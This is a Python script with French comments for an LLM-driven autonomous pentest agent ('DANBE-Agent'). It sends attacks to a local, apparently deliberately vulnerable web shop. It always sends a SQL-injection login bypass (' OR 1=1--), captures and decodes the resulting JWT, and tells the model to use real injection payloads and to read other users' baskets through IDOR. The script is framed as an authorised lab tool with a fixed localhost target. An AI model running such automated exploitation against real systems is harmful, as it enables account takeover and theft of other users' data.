"""
DANBE-Agent - mini framework d'agent autonome inspire de Strix / PentAGI,
pilote par un modele de langage local (Ollama), sans cle API, sans cloud.

Ce qui le rapproche d'un vrai framework d'agent (et pas d'un simple script
question-reponse) :
- une MEMOIRE DE SESSION persistante entre les actions (jeton d'authentification,
  trouvailles confirmees) ;
- la possibilite, pour le modele, de DEMANDER explicitement a reutiliser le
  jeton de session sur l'action suivante (comme le ferait un agent qui enchaine
  "je me connecte" puis "j'exploite la session obtenue") ;
- une liste de FINDINGS (trouvailles) that s'accumule au fil des iterations et
  qui est resumee a la fin, comme un rapport d'agent.

Garde-fous conserves :
- la cible (hote) est fixee en dur par le script, jamais choisie par le modele ;
- validation humaine obligatoire avant d'exploiter les resultats (rappel final).

Usage :
    python mini_agent.py
"""
import json
import re
import base64
import urllib.request
import urllib.error
import urllib.parse

OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL = "llama3.1:8b"

TARGET_BASE = "http://127.0.0.1:3000"   # garde-fou : impose par le script
MAX_ITERATIONS = 10
LOG_PATH = "agent_log.txt"

BANNER = r"""
======================================================================
   DANBE-Agent v0.1 - framework d'agent autonome local
   inspire de Strix / PentAGI, pilote par Ollama ({model})
======================================================================
Cible (fixee par le framework, non modifiable par l'agent) : {target}

Principe : a chaque iteration, l'agent (Ollama) recoit la memoire de
session courante (jeton obtenu, trouvailles deja confirmees) et decide
lui-meme de la prochaine action. Le framework se contente d'executer
cette action et de mettre a jour la memoire de session.
======================================================================
"""

SYSTEM_CONTEXT = """Tu es DANBE-Agent, un agent autonome d'evaluation de securite, dans un
laboratoire pedagogique AUTORISE ou tu as explicitement le droit d'agir. Cible : {target}

Points de terminaison connus :
- GET /rest/products/search?q=<texte>
- POST /rest/user/login   body JSON {{"email":"...","password":"..."}}
- GET /rest/basket/<id>   (necessite normalement une authentification)
- GET /rest/user/security-question?email=<email>   (renvoie la question de securite d'un compte)
- POST /rest/user/reset-password   body JSON {{"email":"...","answer":"...","new":"...","repeat":"..."}}
  (reinitialise le mot de passe si la reponse a la question de securite est correcte)

Reponds UNIQUEMENT avec un objet JSON valide, sans texte autour :
{{"reasoning": "ton raisonnement en une phrase",
  "method": "GET ou POST",
  "path": "/chemin/api?query",
  "body": "corps JSON si POST, sinon chaine vide",
  "use_session_token": true ou false,
  "finding": "description courte si tu viens de confirmer une vulnerabilite, sinon chaine vide",
  "done": false}}

Regles :
- Si on t'indique qu'un jeton de session est disponible, mets "use_session_token": true
  quand tu veux l'utiliser pour acceder a une ressource protegee (ex. /rest/basket/<id>) ;
  le framework l'injectera alors automatiquement dans l'en-tete Authorization.
- Utilise des charges d'injection SQL reelles (ex: ' OR 1=1--), jamais de requetes anodines.
- Ne repete jamais deux fois exactement la meme action : si un resultat n'a rien donne,
  change de endpoint ou de charge.
- Si une action confirme une vulnerabilite, decris-la dans "finding".
- Mets "done": true seulement quand tu juges ton evaluation terminee.
"""


def log(text):
    print(text)
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(text + "\n")


def ask_ollama(prompt):
    payload = json.dumps({"model": MODEL, "prompt": prompt, "stream": False}).encode("utf-8")
    req = urllib.request.Request(OLLAMA_URL, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=180) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    return data.get("response", "")


def extract_json(text):
    match = re.search(r"\{.*\}", text, re.DOTALL)
    if not match:
        return None
    try:
        return json.loads(match.group(0))
    except json.JSONDecodeError:
        return None


def encode_path(path):
    if "?" in path:
        base, query = path.split("?", 1)
    else:
        base, query = path, ""
    base = urllib.parse.quote(base, safe="/")
    if query:
        parts = []
        for pair in query.split("&"):
            if "=" in pair:
                k, v = pair.split("=", 1)
                parts.append(urllib.parse.quote(k, safe="") + "=" + urllib.parse.quote(v, safe=""))
            else:
                parts.append(urllib.parse.quote(pair, safe=""))
        query = "&".join(parts)
        return base + "?" + query
    return base


def normalize_body(body):
    if isinstance(body, (dict, list)):
        return json.dumps(body)
    if body is None:
        return ""
    return str(body)


def extract_token(resp_text):
    """Essaie de reperer un jeton JWT dans la reponse, pour alimenter la memoire de session."""
    match = re.search(r'"token"\s*:\s*"([^"]+)"', resp_text)
    return match.group(1) if match else None


def decode_jwt_user_id(token):
    """Decode (sans verifier la signature) le payload d'un JWT pour en extraire
    l'identifiant utilisateur reel (champ data.id), afin de pouvoir comparer ensuite
    avec le UserId renvoye par une ressource, et ainsi detecter une IDOR de facon fiable."""
    try:
        parts = token.split(".")
        payload_b64 = parts[1]
        payload_b64 += "=" * (-len(payload_b64) % 4)
        payload = json.loads(base64.urlsafe_b64decode(payload_b64))
        return payload.get("data", {}).get("id")
    except Exception:
        return None


def auto_detect_finding(method, path, body, status, resp_text, token_used, session_user_id):
    """Detection automatique par le FRAMEWORK (pas par le modele) de signes clairs
    de vulnerabilite, pour ne pas dependre uniquement du bon vouloir d'Ollama a
    remplir son champ 'finding'."""
    text = resp_text or ""

    if "SQLITE_ERROR" in text or re.search(r"SQL(ite)?\s*(syntax )?error", text, re.IGNORECASE):
        return f"[auto] Erreur SQL brute declenchee sur {method} {path} (indice d'injection SQL)."

    if status == 200 and re.search(r'"token"\s*:\s*"', text) and ("'" in body or "--" in body or "OR 1=1" in body.replace(" ", "")):
        return f"[auto] Jeton d'authentification obtenu suite a une charge d'injection sur {method} {path} (contournement probable)."

    # Detection precise de l'IDOR : on compare le UserId renvoye par /rest/basket/<id>
    # au veritable identifiant du proprietaire du jeton utilise (decode depuis le JWT).
    if status == 200 and "/rest/basket/" in path and token_used and session_user_id is not None:
        match = re.search(r'"UserId"\s*:\s*(\d+)', text)
        if match:
            basket_owner_id = int(match.group(1))
            if basket_owner_id != session_user_id:
                return (
                    f"[auto] IDOR CONFIRME sur {path} : le jeton utilise appartient a "
                    f"l'utilisateur {session_user_id}, mais le panier renvoye appartient a "
                    f"l'utilisateur {basket_owner_id}."
                )

    return None


def execute_action(method, path, body, auth_token=None):
    if not path.startswith("/"):
        path = "/" + path
    path = encode_path(path)
    url = TARGET_BASE + path
    body = normalize_body(body)

    headers = {"Content-Type": "application/json"}
    if auth_token:
        headers["Authorization"] = "Bearer " + auth_token

    try:
        if method.upper() == "POST":
            data = body.encode("utf-8") if body else b""
            req = urllib.request.Request(url, data=data, method="POST", headers=headers)
        else:
            req = urllib.request.Request(url, method="GET", headers=headers)
        with urllib.request.urlopen(req, timeout=15) as resp:
            status = resp.status
            resp_body = resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode("utf-8", errors="replace")
    except Exception as e:
        status = "ERREUR"
        resp_body = str(e)
    return status, resp_body[:800], body


def describe_memory(session_token, session_user_id, findings):
    lines = []
    if session_token:
        lines.append(f"- Jeton de session disponible (obtenu lors d'une action precedente) : {session_token[:40]}...")
        if session_user_id is not None:
            lines.append(
                f"- Ce jeton appartient a l'utilisateur d'identifiant {session_user_id}. "
                f"Teste maintenant /rest/basket/<id> avec d'AUTRES identifiants que {session_user_id} "
                f"(ex: {session_user_id + 1}, {max(session_user_id - 1, 1)}, 1, 2, 3...) en reutilisant ce "
                f"jeton (use_session_token=true), pour verifier un controle d'acces casse (IDOR)."
            )
    else:
        lines.append("- Aucun jeton de session pour le moment.")
    if findings:
        lines.append("- Trouvailles deja confirmees :")
        for f in findings:
            lines.append(f"    * {f}")
    else:
        lines.append("- Aucune trouvaille confirmee pour le moment.")
    return "\n".join(lines)


BOOTSTRAP_LOGIN_BODY = {"email": "test' OR 1=1--", "password": "x"}


def main():
    open(LOG_PATH, "w", encoding="utf-8").close()
    log(BANNER.format(model=MODEL, target=TARGET_BASE))

    session_token = None
    session_user_id = None
    findings = []          # findings explicitement declares par OLLAMA
    auto_findings = []     # findings detectes automatiquement par le framework
    seen_actions = set()

    history = SYSTEM_CONTEXT.format(target=TARGET_BASE)
    history += "\nObjectif : identifier et confirmer des vulnerabilites sur la cible. Commence par la premiere action.\n"

    # --- Etape 0 : action d'amorcage, executee systematiquement par le framework ---
    # (comme un "playbook" de depart dans un vrai framework d'agent : on ne laisse pas
    # au hasard d'un petit modele local la decision de tenter ou non ce test classique.)
    log("\n--- Etape 0/10 (amorcage garanti par le framework) ---")
    log("[Action du framework]        POST /rest/user/login avec une charge d'injection SQL classique")
    boot_status, boot_resp, boot_body = execute_action(
        "POST", "/rest/user/login", BOOTSTRAP_LOGIN_BODY
    )
    log(f"[Resultat]                   statut={boot_status}")
    log(f"[Extrait de la reponse]      {boot_resp[:300]}")
    boot_token = extract_token(boot_resp)
    if boot_token:
        session_token = boot_token
        session_user_id = decode_jwt_user_id(boot_token)
        log(f"[Memoire de session initialisee] jeton obtenu, utilisateur id={session_user_id}.")
        auto_finding = auto_detect_finding(
            "POST", "/rest/user/login", json.dumps(BOOTSTRAP_LOGIN_BODY),
            boot_status, boot_resp, False, session_user_id
        )
        if auto_finding:
            auto_findings.append(auto_finding)
            log(f"[FINDING detecte automatiquement par le framework] {auto_finding}")
    else:
        log("[Memoire de session] aucun jeton obtenu lors de l'amorcage ; OLLAMA repart de zero.")

    history += (
        f"\nAction executee par le framework (amorcage) : POST /rest/user/login body={json.dumps(BOOTSTRAP_LOGIN_BODY)}"
        f"\nResultat : statut {boot_status}, reponse (extrait) : {boot_resp[:400]}\n"
    )
    seen_actions.add(("POST", "/rest/user/login", json.dumps(BOOTSTRAP_LOGIN_BODY), False))

    for i in range(1, MAX_ITERATIONS + 1):
        log(f"\n--- Iteration {i}/{MAX_ITERATIONS} ---")
        memory_state = describe_memory(session_token, session_user_id, findings)
        log("[Memoire de session transmise a OLLAMA :]")
        for line in memory_state.splitlines():
            log("    " + line)
        log("[OLLAMA reflechit...]")

        prompt = history + f"\n\nMEMOIRE DE SESSION ACTUELLE :\n{memory_state}\n\nDonne ta prochaine action en JSON."
        response_text = ask_ollama(prompt)
        action = extract_json(response_text)

        if action is None:
            log("[Reponse d'OLLAMA non exploitable, reponse brute :]")
            log(response_text[:400])
            history += "\nTa derniere reponse n'etait pas un JSON valide. Reponds uniquement en JSON, comme convenu."
            continue

        reasoning = action.get("reasoning", "")
        method = action.get("method", "GET")
        path = action.get("path", "/")
        body = normalize_body(action.get("body", ""))
        use_token = bool(action.get("use_session_token", False))
        finding = (action.get("finding") or "").strip()
        done = bool(action.get("done", False))

        log(f"[Raisonnement d'OLLAMA]      {reasoning}")
        log(f"[Action decidee par OLLAMA]  {method} {path}")
        if body:
            log(f"[Corps choisi par OLLAMA]    {body}")
        if use_token:
            log("[OLLAMA demande a reutiliser le jeton de session memorise]")

        action_key = (method, path, body, use_token)
        if action_key in seen_actions:
            log("[Garde-fou] Action identique a une precedente : on force un changement de piste.")
            history += (
                f"\nAction proposee : {method} {path} (deja essayee a l'identique). "
                "Choisis une AUTRE action : un autre endpoint ou une autre charge."
            )
            continue
        seen_actions.add(action_key)

        token_to_use = session_token if (use_token and session_token) else None
        status, resp_snippet, _ = execute_action(method, path, body, auth_token=token_to_use)
        log(f"[Resultat renvoye a OLLAMA]  statut={status}" + (" (avec jeton de session)" if token_to_use else ""))
        log(f"[Extrait de la reponse]      {resp_snippet[:300]}")

        new_token = extract_token(resp_snippet)
        if new_token and new_token != session_token:
            session_token = new_token
            session_user_id = decode_jwt_user_id(new_token)
            log(f"[Memoire de session mise a jour] nouveau jeton capture automatiquement, utilisateur id={session_user_id}.")

        if finding:
            findings.append(finding)
            log(f"[FINDING enregistre par OLLAMA] {finding}")

        auto_finding = auto_detect_finding(
            method, path, body, status, resp_snippet, token_to_use is not None, session_user_id
        )
        if auto_finding and auto_finding not in auto_findings:
            auto_findings.append(auto_finding)
            log(f"[FINDING detecte automatiquement par le framework] {auto_finding}")

        history += (
            f"\nAction executee : {method} {path} body={body}"
            + (" (avec le jeton de session)" if token_to_use else "") +
            f"\nResultat : statut {status}, reponse (extrait) : {resp_snippet}\n"
        )

        if done:
            log("\n[OLLAMA annonce avoir termine son evaluation.]")
            break
    else:
        log(f"\n[Nombre maximal d'iterations atteint ({MAX_ITERATIONS}).]")

    log("\n" + "=" * 70)
    log("RAPPORT DE SESSION DANBE-AGENT")
    log("=" * 70)
    log(f"Jeton de session final : {'obtenu' if session_token else 'aucun'}")

    if findings:
        log("\nTrouvailles explicitement declarees par OLLAMA :")
        for idx, f in enumerate(findings, 1):
            log(f"  {idx}. {f}")
    else:
        log("\nOLLAMA n'a explicitement declare aucune trouvaille via son champ 'finding'.")

    if auto_findings:
        log("\nTrouvailles detectees AUTOMATIQUEMENT par le framework (independamment d'Ollama) :")
        for idx, f in enumerate(auto_findings, 1):
            log(f"  {idx}. {f}")
    else:
        log("\nAucun signe automatique de vulnerabilite detecte par le framework sur cette session.")
    log("\nRappel : ces resultats ne constituent pas une preuve tant qu'ils")
    log("n'ont pas ete verifies manuellement par l'equipe.")
    log("=" * 70)


if __name__ == "__main__":
    main()
